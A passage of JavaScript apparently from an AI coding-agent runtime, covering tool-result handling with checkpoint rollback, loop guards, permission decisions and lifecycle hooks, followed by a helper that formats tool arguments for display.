                success: toolSucceeded,
                reason: interrupted
                  ? "agent tool interrupted"
                  : toolError ||
                    (toolResult && typeof toolResult === "object"
                      ? toolResult.error
                      : null) ||
                    "agent tool failed",
              },
            );
            managedCheckpointSettled = true;
            if (toolResult && typeof toolResult === "object") {
              toolResult.managedCheckpoint = managedCheckpoint;
            }
            yield {
              type: "managed-checkpoint-settled",
              phase: managedCheckpoint?.skipped
                ? "unavailable"
                : toolSucceeded
                  ? "committed"
                  : "rolled_back",
              id: managedCheckpoint?.checkpointId || null,
              transaction_id: managedCheckpoint?.transactionId || null,
              evidence_digest:
                managedCheckpoint?.evidence?.evidenceDigest || null,
              coverage: managedCheckpoint?.coverage || "none",
              file_coverage: managedCheckpoint?.fileCoverage || "none",
              reason: managedCheckpoint?.reason || null,
              tool: toolName,
              tool_use_id: call.id,
              turn_id: `${runId}:t${budget.consumed}`,
            };
          } catch (checkpointError) {
            toolError = checkpointError.message;
            toolResult = {
              error: `[Managed checkpoint] ${checkpointError.message}. Manual recovery/adjudication is required before this workspace is reused.`,
              managedCheckpoint: {
                status: "recovery_required",
                coverage: "none",
                code: checkpointError.code || null,
                transactionId: checkpointError.transactionId || null,
                checkpointId: checkpointError.checkpointId || null,
                settlement: checkpointError.settlement || null,
                originalToolError:
                  toolResult && typeof toolResult === "object"
                    ? toolResult.error || null
                    : null,
              },
            };
            yield {
              type: "managed-checkpoint-error",
              phase: checkpointError.settlement || "settle",
              tool: toolName,
              error: checkpointError.message,
              code: checkpointError.code || null,
              transaction_id: checkpointError.transactionId || null,
              checkpoint_id: checkpointError.checkpointId || null,
              coverage: "none",
              recovery_required: true,
              tool_use_id: call.id,
              turn_id: `${runId}:t${budget.consumed}`,
            };
          }
        }

        throwIfAborted(signal);

        // Append budget warning to tool result so the LLM sees it
        const warningMsg = budget.toWarningMessage();
        // Cap an individual tool result so one giant output can't blow the
        // context — but tell the model when we cut it (no more silent
        // mid-content slice). See MAX_TOOL_RESULT_CHARS / capToolResultString.
        const resultStr = serializeForNextRequest(call, toolResult, toolError);
        recordSubtreeMutation(toolName, toolArgs, toolResult);
        if (
          usesTaskChecklist &&
          !effectiveToolOptions.externalToolExecutors?.[toolName]
        )
          observeTaskChecklist(toolName, toolResult);
        const taskAdvanced = recordTaskProgress(
          toolName,
          toolResult,
          toolArgs,
          runId,
        );
        remoteReadLoopGuard.record(
          toolName,
          toolResult,
          toolArgs,
          taskAdvanced,
        );
        explicitPrCloseActionGuard.record(toolName, toolArgs, toolResult);
        if (toolName === "edit_file_hashed")
          readFileLoopGuard.recordEditRecovery(toolResult);
        readFileLoopGuard.record(
          toolName,
          toolResult,
          taskAdvanced,
          fileDeliveryInProgress &&
            !effectiveToolOptions.externalToolExecutors?.[toolName]
            ? toolArgs
            : null,
          call.id,
        );
        const toolContent = warningMsg
          ? `${resultStr}\n\n${warningMsg}`
          : resultStr;

        const decision = permissionDecision(call.id, toolName, toolResult);
        yield {
          type: "tool-result",
          tool: toolName,
          result: toolResult,
          error: toolError,
          tool_use_id: call.id,
          turn_id: `${runId}:t${budget.consumed}`,
          ...(workflowBinding || {}),
          permission_decision_id: decision?.id || null,
          permission_decision: decision,
        };

        const nestedOutcomeUnknown = _workflowNestedToolOutcomeUnknown(
          workflowBinding,
          toolName,
          toolResult,
        );
        if (nestedOutcomeUnknown) throw nestedOutcomeUnknown;

        appendMessages({
          role: "tool",
          content: toolContent,
          tool_call_id: call.id,
        });
        const failed = emitToolHookLifecycle({
          tool: toolName,
          args: toolArgs,
          result: toolResult,
          error: toolError,
          sessionId: options.sessionId || null,
          turnId,
          toolUseId: call.id,
          cwd: options.cwd || process.cwd(),
          emit: lifecycleHookEmitter,
        });
        toolBatchRecords.push({
          tool: toolName,
          toolUseId: call.id,
          failed,
        });
      } finally {
        if (
          managedCheckpointHandle &&
          !managedCheckpointHandle.skipped &&
          !managedCheckpointSettled &&
          !managedCheckpointSettlementAttempted
        ) {
          try {
            managedCheckpointSettlementAttempted = true;
            settleManagedToolCheckpoint(managedCheckpointHandle, {
              success: false,
              reason:
                "agent event consumer closed before managed tool settlement",
            });
            managedCheckpointSettled = true;
          } catch (abandonError) {
            // Async-generator return() executes this finally. Propagate a
            // settlement failure so cancellation cannot silently strand a
            // PREPARED transaction or advertise recoverable/full evidence.
            abandonError.message = `managed checkpoint cancellation rollback failed: ${abandonError.message}`;
            // Intentionally override the generator's pending return(): a failed
            // rollback is security-relevant and must remain observable.
            // eslint-disable-next-line no-unsafe-finally
            throw abandonError;
          }
        }
      }
    }
    emitToolBatchHookLifecycle({
      records: toolBatchRecords,
      sessionId: options.sessionId || null,
      turnId,
      cwd: options.cwd || process.cwd(),
      parallel: false,
      emit: lifecycleHookEmitter,
    });
  }

  // Budget exhausted — flush any child usage the final iteration produced,
  // then yield exhaustion event + final message
  await _awaitBackgroundUsageSettlement(
    backgroundSubAgents,
    backgroundUsageFailureState,
  );
  yield* _drainSubAgentUsage(subAgentUsageSink);
  yield { type: "iteration-budget-exhausted", budget: budget.limit };
  yield {
    type: "response-complete",
    content: `(Iteration budget exhausted — ${budget.toSummary()})`,
  };
  yield { type: "run-ended", runId, reason: "budget-exhausted" };
}

// ─── Format helpers ───────────────────────────────────────────────────────

export function formatToolArgs(name, args) {
  switch (name) {
    case "read_file":
      return args.path;
    case "write_file":
      return `${args.path} (${args.content?.length || 0} chars)`;
    case "edit_file":
      return args.path;
    case "edit_file_hashed":
      return `${args.path} @${args.anchor_hash}`;
    case "delete_file":
      return args.path;
    case "move_file":
      return `${args.path} → ${args.target_path}`;
    case "run_shell":
      return args.run_in_background
        ? `${args.command} (background)`
        : args.command;
    case "check_shell":
      return args.task_id
        ? `${args.task_id}${args.kill ? " (kill)" : ""}`
        : "list";
    case "git":
      return args.command;
    case "search_files":
      return args.pattern;
    case "code_intelligence":
      return args.action === "workspace_symbols"
        ? `${args.action} ${args.query || ""}`.trim()
        : `${args.action} ${args.file || ""}${args.line != null ? `:${args.line}:${args.col}` : ""}`.trim();
    case "list_dir":
      return args.path || ".";
    case "run_skill":
      return `${args.skill_name}: ${(args.input || "").substring(0, 50)}`;
    case "list_skills":
      return args.category || args.query || "all";
    case "run_code":
      return `${args.language} (${(args.code || "").length} chars)`;
    case "spawn_sub_agent":
      return `[${args.role}] ${(args.task || "").substring(0, 60)}`;
    case "search_sessions":
      return `"${(args.query || "").substring(0, 60)}"`;
    case "notify":
      return `${args.level || "info"}: ${(args.title || "").substring(0, 50)}`;
    case "publish_artifact":
      return `${args.kind || "other"}: ${(args.title || args.path || "").substring(0, 60)}`;
    case "browser_state":
      return `tab=${args.tab ?? 0} port=${args.port ?? 9222}${args.reload ? " reload" : ""}`;
    case "browser_act": {
      const kinds = Array.isArray(args.actions)
        ? args.actions.map((a) => a?.type).filter(Boolean)
        : [];
      const head = kinds.slice(0, 4).join(",");
      return `${kinds.length} action(s)${head ? `: ${head}` : ""}${kinds.length > 4 ? ",…" : ""} tab=${args.tab ?? 0} port=${args.port ?? 9222}`;
    }
    case "schedule":
      return args.action === "cron"
        ? `cron ${args.cron || ""}${args.timezone ? ` [${args.timezone}]` : ""}`.trim()
        : args.action === "monitor"
          ? `monitor ${(args.command || "").substring(0, 40)}`.trim()
          : args.action === "wakeup"
            ? `wakeup +${args.delay || "0s"}`
            : String(args.action || "");
    default:
      return JSON.stringify(args).substring(0, 60);
  }
}
